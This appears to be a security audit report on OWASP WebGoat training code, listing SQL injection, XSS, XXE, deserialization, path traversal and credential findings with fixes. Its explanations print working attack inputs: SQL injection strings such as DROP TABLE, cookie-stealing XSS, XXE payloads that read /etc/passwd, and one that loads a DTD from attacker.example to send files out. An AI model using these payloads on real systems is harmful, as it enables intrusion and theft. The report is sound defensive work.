## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in access_log query via `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult completed(@RequestParam String action_string) {
    return injectableQueryAvailability(action_string);
}

...
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter is directly concatenated into the SQL statement and executed with a plain `java.sql.Statement` (no `PreparedStatement` or parameter binding). An attacker can submit a value such as `%' OR '1'='1` to bypass the LIKE filter and dump all rows of `access_log`, or terminate the statement and append arbitrary SQL (e.g. `'; DROP TABLE access_log; --`, which is precisely the lesson's destructive payload) since `Statement.execute*` allows multiple/batch statements depending on the driver (HSQLDB in WebGoat allows it). Impact: full read access to database contents via union/error-based injection, data modification/deletion (table drop), and — as a side effect visible in this code — the raw `SQLException` message is reflected back to the user at lines 79–82, giving attackers a reliable error-based injection oracle. Fix: use a parameterized query (`PreparedStatement` with `?` bound to `action`).

### [LOW] Reflected exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-209
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw database exception message (which includes parts of the attacker-supplied SQL) is returned verbatim to the client. This leaks internal schema/driver details to attackers and provides direct feedback that facilitates error-based SQL injection exploitation. Catch-and-sanitize exceptions before returning them in responses.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized concatenation of `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `login_count` is correctly bound via a PreparedStatement parameter (`query.setInt(1, count)`), the `accountName` value (the `userid` request parameter) is concatenated directly into the SQL string before the statement is prepared. An attacker can submit `userid=1 OR 1=1` (or any arbitrary SQL, e.g. `userid=1 OR 1=1; --` depending on driver support) to manipulate the query logic, bypass the intended row-count restriction, and dump arbitrary rows from `user_data`. The results are returned to the client via `SqlInjectionLesson5a.writeTable(results, resultsMetaData)`, directly exposing all columns of the retrieved records. The correct fix is to parameterize the second predicate as well (`... WHERE Login_Count = ? and userid = ?` with `query.setString(2, accountName)`).

### [LOW] Reflected XSS — attacker-controlled input echoed unencoded into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82` (also lines 61, 90, 97, 104, 114)
- **CWE**: CWE-79
- **Evidence**:
```java
.output("Your query was: " + queryString.replace("?", login_count))
```
- **Explanation**: The constructed query string embeds the raw, attacker-supplied `userid` (`accountName`) parameter, and in every response path (including the `SQLException` handler and the generic `Exception` handler) this string is placed verbatim into the `output` field, which the WebGoat UI renders as HTML (note the unencoded `<br>` tags concatenated alongside it). An attacker submitting `userid=<img src=x onerror=alert(document.cookie)>` achieves reflected JavaScript execution in the victim's browser within the trusted WebGoat origin. This is mitigated in impact by WebGoat's nature (a self-contained training application where the "attacker" is typically the user themselves), hence LOW severity, but any deployment where the endpoint is reachable by multiple users should HTML-encode all reflected user input before inclusion in the response.

### [LOW] Verbose SQL error message disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:104`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output(sqle.getMessage() + "<br> Your query was: " + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: Raw `SQLException.getMessage()` is returned to the client, leaking internal database details (schema/table names, driver-specific syntax errors, possibly connection info in some drivers). This is deliberately exploited in the lesson workflow to tune injections, but in a real application it would assist an attacker in fingerprinting the database backend and crafting targeted payloads. Errors should be logged server-side and replaced with a generic message in responses.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in employee lookup query built via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
    protected AttackResult injectableQueryConfidentiality(String name, String auth_tan) {
      StringBuilder output = new StringBuilder();
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: Both `name` and `auth_tan` are unvalidated, unsanitized HTTP request parameters (`@RequestParam`) concatenated directly into the SQL statement, which is executed at line 62 via `statement.executeQuery(query)`. An attacker can submit e.g. `name=' OR 1=1 --` (with any `auth_tan`) to bypass the `auth_tan` condition and dump all rows of the `employees` table, exfiltrating confidential data (salaries, TANs) of other users. Any arbitrary SQL that fits the SELECT grammar (UNION-based extraction from other tables, subqueries) is also possible. Impact: full confidentiality breach of the database accessible to the application user. The query must use a `PreparedStatement` with bound parameters.

### [HIGH] Second-order SQL injection into audit/access log table
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
    String logQuery =
        "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

    try {
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      statement.executeUpdate(logQuery);
```
- **CWE note**: additionally CWE-117 (log injection) since attacker-controlled data is embedded in log records.
- **Explanation**: The `log(connection, query)` call at line 61 passes the user-influenced query string as `action`. The lone mitigation is `action.replace('\'', '"')`, which only swaps single quotes — it does not neutralize the payload for an INSERT context. An attacker can inject a double quote followed by SQL metacharacters (e.g. `name` containing `") ; DROP TABLE access_log; --` after the quote-replacement converts the original quote, or simply `x", (SELECT ...)) --`) to execute arbitrary statements (stacked queries where the driver permits) against the `access_log` table or pollute/corrupt log records. This is a genuine injection sink: user input → string-built INSERT → `executeUpdate`. It must also use a parameterized `PreparedStatement`.

### [MEDIUM] Reflected XSS through unsanitized SQL error messages and query results
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:88-90, 93-96, 118`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }
```
and
```java
        for (int i = 1; i < (numColumns + 1); i++) {
          table.append("<td>" + results.getString(i) + "</td>");
        }
```
- **Explanation**: Exception messages (`e.getMessage()`) are echoed back wrapped in raw HTML, and stored database values (`results.getString(i)`) are concatenated into an HTML `<table>` without HTML-encoding. The query results include attacker-controlled strings (e.g. values inserted via the log injection above, or strings supplied in the `name` parameter echoed through returned rows), which are rendered in the victim's browser as part of the lesson output. An attacker can store or reflect `<script>` payloads that execute in the session of any user viewing the output, enabling session hijacking or actions on behalf of the victim. All dynamic content must be HTML-escaped before being placed into the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

This is WebGoat training code whose purpose is to demonstrate SQL injection, so the injection is intentional — but it is a real, exploitable vulnerability in this code, and there is also a secondary XSS issue. Findings below:

### [HIGH] SQL Injection via string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-65`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
SqlInjectionLesson8.log(connection, queryInjection);
statement.execute(queryInjection);
```
- **Explanation**: The unvalidated, unescaped HTTP request parameters `name` and `auth_tan` (bound via `@RequestParam` at line 44) are concatenated directly into a SQL statement that is executed with `statement.execute()`. An attacker can terminate the string literal and append arbitrary SQL (e.g., `name = Smith' --` to bypass authentication of the `auth_tan` check, or stack a malicious `UPDATE employees SET salary = ...` statement). The lesson's own success condition proves exploitability: an attacker who submits an UPDATE to raise John's salary above the max salary gets the transaction committed (line 72), permanently mutating the database. On a real system this would allow authentication bypass, full read/write of database contents, and potentially stacked-query attacks. A `PreparedStatement` with parameter binding should be used instead.

### [MEDIUM] Reflected XSS through database error message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: The raw `SQLException` message is concatenated into the HTTP response without HTML encoding. HSQLDB error messages include portions of the offending SQL text, which contains the attacker-controlled `name`/`auth_tan` parameters. For example, submitting `name` = `<script>alert(1)</script>` with a quote that breaks the query causes the driver to echo the payload back in the error message, which is then rendered in the browser. Because the endpoint returns an `AttackResult` whose `output` is rendered as HTML by the client, this yields reflected XSS (session/cookie theft, actions on behalf of the victim). The exception message should be logged server-side and a generic, encoded message returned to the client.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of user-controlled XML with XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw `payload` request parameter is deserialized directly by XStream with no security framework configured (`XStream.addPermission`/`allowTypes` is never called). By default, XStream can instantiate arbitrary classes from attacker-supplied XML, which enables classic XStream gadget-chain remote code execution, such as the documented CVE-2013-7285 dynamic-proxy technique that this lesson's own comment at line 49–50 references. An attacker can POST a crafted XML payload (e.g., a `map`/`dynamic-proxy` gadget targeting classes on the classpath such as `EventHandler` or `ProcessBuilder`-based chains) to `/VulnerableComponents/attack1` and achieve arbitrary command execution in the application's JVM. The string sanitization at lines 34–40 (stripping `+`, CR/LF, etc.) is a cosmetic attempt to normalize the input and provides no defense against deserialization gadgets. The vulnerability applies to any version of XStream unless a strict type allowlist (`XStream.addPermission(NoTypePermission.NONE)` plus explicit `allowTypes`) is configured; several known CVEs (e.g., CVE-2021-21344, CVE-2021-29505) bypass even partial frameworks, so version must be verified and deserialization of untrusted input eliminated or restricted.

_Note: this endpoint appears to be an intentionally vulnerable WebGoat training lesson; in a production codebase this would be a critical finding requiring remediation (pin XStream with a strict security framework, or remove deserialization of user input entirely)._

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS — unvalidated user input concatenated into HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The request parameter `field1` is concatenated directly into the `cart` HTML string without any output encoding or sanitization, and the resulting string is returned to the client via `AttackResult.output(...)` (lines 79, 84, 89), where the WebGoat UI renders it as HTML. An attacker who induces a victim to submit a crafted request (e.g., via a phishing link to `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=...`) achieves arbitrary JavaScript execution in the victim's session context (cookie theft, session hijacking, action forging). The `XSS_PATTERN` check (lines 31–34, 52, 74) is not a defense — it merely validates that the payload matches the expected lesson pattern; any payload that does not match `<script>alert(...)</script>` verbatim (e.g., `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, or `<ScRiPt>` variants bypassing the regex) is still reflected unencoded.

*Note: this is an intentionally vulnerable lesson endpoint in the WebGoat training application, but the sink itself is a genuine reflected XSS that exists in the running application and is exploitable by any authenticated user of the instance.*

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] Blind XXE via unsafe XML parsing of user-controlled comment
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```java
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint passes the raw, user-supplied request body (`@RequestBody String commentStr`) directly into `comments.parseXml(commentStr, false)`. The `false` flag disables the hardened parser features (secure processing / disallowing DTDs and external entities), so the XML parser resolves external entities. An attacker can POST a document such as:

```xml
<?xml version="1.0"?>
<!ENTITY % file SYSTEM "file:///{webgoatHome}/XXE/<user>/secret.txt">
<!ENTITY % dtd SYSTEM "https://attacker.example/evil.dtd">
%dtd;
<comment><text>&send;</text></comment>
```

or use a parameter-entity exfiltration payload to send the contents of arbitrary local files (here, the per-user `secret.txt` written by `createSecretFileWithRandomContents`, but any file readable by the WebGoat process, e.g. `/etc/passwd`, configuration files with credentials) to an attacker-controlled endpoint (WebWolf in this lesson's design). Because the parsed content is not echoed back in the response, the XXE is *blind*, but out-of-band retrieval via an external DTD (OOB-XXE) fully discloses file contents. Impact: arbitrary local file read from the server, and potential SSRF by pointing the entity at internal `http://` URLs. The correct behavior is to pass `true` (or otherwise configure the parser to disallow DTDs/external entities) when parsing untrusted XML.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection — external DTD/entity resolution is enabled and only conditionally disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `XMLInputFactory` is created with default settings, which allow resolution of external DTDs and entities. The hardening properties (`ACCESS_EXTERNAL_DTD`, `ACCESS_EXTERNAL_SCHEMA`) are only applied when the `securityEnabled` flag is `true` — and the in-code comment ("TODO fix me disabled for now") indicates it is intentionally passed as `false` by callers. An attacker who controls the `xml` string (the user-supplied comment posted to the lesson endpoint) can submit a document such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<comment><author>a</author><text>&xxe;</text></comment>
```

The parser will resolve the external entity and the file contents (or an internal network URL, enabling SSRF, e.g. `http://169.254.169.254/latest/meta-data/`) are embedded into the returned `Comment` text, which is subsequently rendered back in the comments list — yielding arbitrary local file disclosure, SSRF, and potential denial-of-service via recursive entity expansion ("billion laughs", since `XMLInputFactory` does not restrict entity expansion by default here). Impact: disclosure of secrets such as application configuration, credentials, and internal service probing from the server hosting the application.

Additionally note that even when `securityEnabled` is `true`, `SUPPORT_DTD` is not disabled and `IS_SUPPORTING_EXTERNAL_ENTITIES` is not set to `false`, so the defense relies solely on the access-external properties and is fragile (e.g., it does not cover all resolver paths across JDK/stax implementations).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via XML Content-Type
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
      comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled XML body (`commentStr`) and passes it to `comments.parseXml(..., false)`. The `false` flag indicates that the parser is *not* hardened, i.e. the XML parser used in `CommentsCache` is instantiated with external entity resolution enabled (`FEATURE_SECURE_PROCESSING`/disallow-doctype-decl not set). An attacker who authenticates as any WebGoat user can submit an XML document such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><text>&xxe;</text></comment>
```

The external entity is resolved during parsing and the file contents (or an internal URL, for SSRF via `http://169.254.169.254/...`) end up in the parsed `Comment` text, which is stored in the shared `CommentsCache` and rendered back to the user — a classic XXE file-disclosure/SSRF primitive. Because this branch triggers simply by sending `Content-Type: application/xml`, exploitation requires no special privileges beyond a valid session.

### [MEDIUM] Detailed exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: The full Java stack trace of any exception raised while parsing attacker-supplied XML is embedded in the HTTP response body. An attacker can use this to fingerprint the server (class paths, library versions), discover internal file system paths, and — in combination with the XXE above — receive direct feedback confirming whether entity resolution succeeded (e.g. `FileNotFoundException` for `file:///etc/shadow` vs. a successful parse), turning the XXE into a reliable blind-file-read oracle. Stack traces should be logged server-side, never returned in the response.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint `POST /xxe/simple` takes a fully attacker-controlled request body (`@RequestBody String commentStr`) and passes it to `parseXml(..., false)` — the `false` flag disables the external-entity/DTD protection (WebGoat's `CommentsCache.parseXml` only hardens the parser when this flag is `true`). An attacker can submit XML containing an external entity declaration, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` and reference `&xxe;` in the comment text. The parsed entity content is stored via `comments.addComment(...)` and rendered back through the comments list, giving a classic out-of-band/in-band XXE: arbitrary local file read, internal SSRF via `http://` entities, and potential DoS via entity-expansion bombs. The `checkSolution` logic (checking for directory names in the comment text) confirms that file-system content read via XXE ends up in the comment text and is returned to the caller, making exfiltration trivial. Any authenticated WebGoat user can exploit this against the host running the application.

### [LOW] Stack trace of internal exception returned in the HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: On any parsing failure, the full Java stack trace of the exception is embedded in the JSON response body (`failed(this).output(error)`). This exposes internal implementation details — class names, file paths, library versions and parser error messages (including, for XXE probing, which entity/protocol was blocked) — to the client. An attacker can use this to fingerprint the server environment and fine-tune exploitation attempts (e.g., iterating external-entity payloads based on parser error output).

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via unvalidated filename in file upload (arbitrary file write/delete)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91-93`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-supplied original filename is used unsanitized in `Path.resolve()`. Since `resolve()` accepts absolute paths and `../` sequences, an attacker who is authenticated (any user of WebWolf) can craft a multipart upload with a filename such as `../../../../etc/cron.d/pwn` or `../../webapps/shell.jsp` and have the file written anywhere on the server filesystem that the application user can write to — outside of the per-user upload directory (`fileLocation/username`). Additionally, `Files.deleteIfExists()` at line 92 is executed with the same attacker-controlled path, so an attacker can first delete an arbitrary file (e.g., an application config file or another user's uploaded file) and then replace it with attacker-controlled content, potentially leading to remote code execution if the write lands in an executable/served location. The filename should be normalized (e.g., `FilenameUtils.getName()` or `Path.normalize()` + validation that the resolved path stays within `destinationDir`) before use.

### [LOW] Server filesystem path disclosure via unauthenticated endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the server-side absolute directory (`webwolf.fileserver.location`) to any caller that can reach the endpoint. Combined with the path traversal above, this gives an attacker exact knowledge of the base directory to traverse out of, making arbitrary-file-write attacks significantly easier to target (e.g., locating the application's working directory or configuration paths). The value should not be exposed to clients.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage/verification via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-86`
- **CWE**: CWE-261 (Weak Encoding for Password) / CWE-916 (Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared and stored in plain text. Any access to the user store (database dump, backup, logs, `UserService` persistence layer) directly exposes every user's credential, and the same password is likely reused by victims on other systems. This is deprecated by Spring Security precisely because it is insecure; `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` should be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application, including state-changing authenticated endpoints (e.g. POST endpoints beyond the intentionally public `/files` and `/requests`, account actions, logout). An attacker who lures an authenticated WebWolf user to a malicious page can forge cross-origin POSTs with the victim's session cookie and perform actions on their behalf. Even if CSRF is intentionally relaxed for the public file-drop endpoints, it should be disabled only for those specific matchers, not globally.

### [MEDIUM] Unauthenticated access to file upload and file serving endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306 (Missing Authorization for Critical Function) / CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```java
auth.requestMatchers(
        HttpMethod.GET,
        "/fileupload/**",
        "/files/**",
        "/landing/**",
        "/PasswordReset/**")
    .permitAll();
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /files` allows any unauthenticated attacker to upload arbitrary files to the server, and `GET /files/**` allows anyone to retrieve files without any authorization check. There is no per-user ownership verification at the routing level, so an attacker can upload content used for phishing/hosting malicious payloads and read files belonging to other users (e.g. `GET /files/<otherUser>/<filename>`) if the file path is derived from user-controllable input. This exposes every user's uploaded data to the unauthenticated internet.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Hardcoded default keystore password and private keystore shipped in classpath
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore defaults to a file bundled inside the application classpath (`goatkeystore.pkcs12`) protected by the trivially guessable password `password`. Anyone who obtains the deployed JAR/WAR can extract the keystore and recover the private key, enabling TLS interception/impersonation of the server (MITM of users connecting over HTTPS) and signing with the server identity. If deployments run without setting `WEBGOAT_KEYSTORE`/`WEBGOAT_KEYSTORE_PASSWORD`, the "secret" is effectively public since it ships in the artifact and source repository.

### [MEDIUM] Spring Boot Actuator env and configprops endpoints exposed
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
management.endpoint.health.show-details=always
```
- **Explanation**: The `env` and `configprops` actuator endpoints are exposed over the web. These endpoints dump the application's configuration, including environment variables and property values such as `WEBGOAT_OAUTH_CLIENTSECRET`, `WEBGOAT_KEYSTORE_PASSWORD`, datasource credentials, and internal topology. Depending on the Spring Boot version, values may be sanitized by default, but combined with `show-details=always` and the broad exposure an unauthenticated attacker (or an authenticated low-privileged user in WebGoat's context) can enumerate the runtime configuration and leak credentials or environment secrets. Unless access is restricted by Spring Security in code, this is sensitive information disclosure.

### [MEDIUM] Full stack traces returned to clients in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response returned to a client contains full Java stack traces. This discloses internal class names, library versions, file system paths, SQL/Hibernate errors, and potentially injected parameter values, which helps an attacker fingerprint frameworks, find vulnerable dependencies, and craft targeted exploits (e.g., via SQL error-based injection revealed in stack traces). Should be `never` in any deployment reachable by untrusted users.

### [LOW] TLS disabled by default, server serves cleartext HTTP
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: TLS is disabled unless the operator explicitly enables it, so sessions, authentication credentials, and lesson data are transmitted over plaintext HTTP by default and are subject to network interception. While this is partly intentional for a training application, it is an insecure default configuration that also propagates to the self-call endpoint at line 52 (`webgoat.mail.url=http://127.0.0.1:...`), meaning internal HTTP callbacks are also unauthenticated cleartext.

### [LOW] Placeholder OAuth client credentials as insecure defaults
- **File**: `src/main/resources/application-webgoat.properties:85`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: If the environment variables are not set, the GitHub OAuth client silently starts with the bogus credentials `dummy`/`dummy`. This guarantees the OAuth login flow fails at runtime rather than failing fast at startup, and it establishes a pattern where a real secret could be committed here as a "default". Failing loudly on missing secrets (no fallback) is the secure configuration.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side code allow authentication as any user
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-287 (Improper Authentication)
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The shared password `bm5nhSkxCXZkKRy4` is hardcoded in JavaScript delivered to the browser, so it is visible to anyone viewing the page source or network traffic. Because the `user` parameter is supplied by the caller, any attacker can replay the request with an arbitrary username and this known password (e.g., `login('admin')` via a crafted POST to `JWT/refresh/login`) and obtain valid access/refresh tokens for that user, fully bypassing authentication.

### [MEDIUM] Session tokens stored in localStorage, susceptible to theft via XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information)
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page's origin. Any XSS vulnerability (or malicious third-party script) in the application can exfiltrate the refresh token, allowing an attacker to mint new access tokens and maintain access to the victim's session even after the access token expires. Refresh tokens should be stored in `HttpOnly`, `Secure` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via `.html()` rendering of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:173 (also 180)
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `feedback` and `output` values returned by the assignment endpoints (see `onSuccessResponse`, lines 120–121) are inserted into the DOM with jQuery `.html()`, which parses and executes embedded HTML/JavaScript. Several lesson endpoints echo user-supplied input back in `output` (e.g., reflected values, posted comments, rendered query results). An attacker who can get attacker-controlled text into an assignment's output (e.g., posting a crafted comment read by another user in a shared session) achieves stored/reflected XSS in the WebGoat context, allowing session/cookie theft or actions on behalf of the victim (solution submissions, lesson reset, etc.). Output should be rendered with `.text()` or sanitized.

### [MEDIUM] Unescaping of serialized content before rendering defeats output encoding
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js`:168
- **CWE**: CWE-116
- **Evidence**:
```js
removeSlashesFromJSON: function (str) {
    // slashes are leftover escapes from JSON serialization by server
    // for every two char sequence starting with backslash,
    // replace them in the text with second char only
    return str.replace(/\\(.)/g, "$1");
},
```
